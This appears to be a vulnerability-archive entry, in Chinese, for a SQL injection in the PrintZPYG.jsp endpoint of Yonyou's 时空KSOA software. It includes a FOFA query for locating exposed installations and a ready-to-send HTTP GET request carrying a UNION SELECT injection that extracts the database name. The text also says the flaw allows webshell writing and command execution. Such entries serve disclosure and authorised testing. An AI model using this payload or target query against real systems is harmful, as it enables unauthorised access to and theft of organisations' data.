---
title: 用友时空KSOA系统接口PrintZPYG.jsp存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友时空KSOA
published: '2024-07-30'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7708.html
biupoc_url: https://poc.biu.life/ti/YbYOwXjtEbXzSIIys3kZS7Gy61Gbfy9kS_mmTiErIpjWYHNBT8xcUPmJvkLcv5e-mu-8esfU89EJn3b2U-695mpIoJC2Ai9UjRNH1BHen8hGxSlJEooVi7I
references:
- https://www.ddpoc.com/DVB-2024-7708.html
---

# 用友时空KSOA系统接口PrintZPYG.jsp存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YbYOwXjtEbXzSIIys3kZS7Gy61Gbfy9kS_mmTiErIpjWYHNBT8xcUPmJvkLcv5e-mu-8esfU89EJn3b2U-695mpIoJC2Ai9UjRNH1BHen8hGxSlJEooVi7I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友时空KSOA
- **收录日期**：2024-07-30
- **PoC 状态**：Public

## 描述

KSOA可以通过不同产品的组合，帮助流通领域企业实现“交易自动化、管理信息化、决策智能化、商务电子化”的目标，满足企业决策层、管理层、操作层不用应用者的需求。用友时空KSOA 软件存在存在sql注入漏洞，可利用该漏洞获取系统敏感信息

## PoC

```http
# 用友时空KSOA系统接口PrintZPYG.jsp存在SQL注入漏洞



用友时空KSOA接口 `/kp//PrintZPYG.jsp` 接口存在SQL注入漏洞，黑客可以利用该漏洞执行任意SQL语句，如查询数据、下载数据、写入webshell、执行系统命令以及绕过登录限制等。



## fofa



```yaml

app="用友-时空KSOA"

```



## poc



```yaml

GET /kp/PrintZPYG.jsp?zpjhid=1%27+union+select+1,2,db_name(),4,5,6,7,8,9,10,11,12,13,14+--+ HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2227.0 Safari/537.36

Connection: close

```







![image-20240729163059414](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202407291630480.png)
```

独立文件：[`pocs/2024/2024_用友时空ksoa系统接口printzpyg-jsp存在sql注入漏洞.http`](../../pocs/2024/2024_用友时空ksoa系统接口printzpyg-jsp存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7708.html
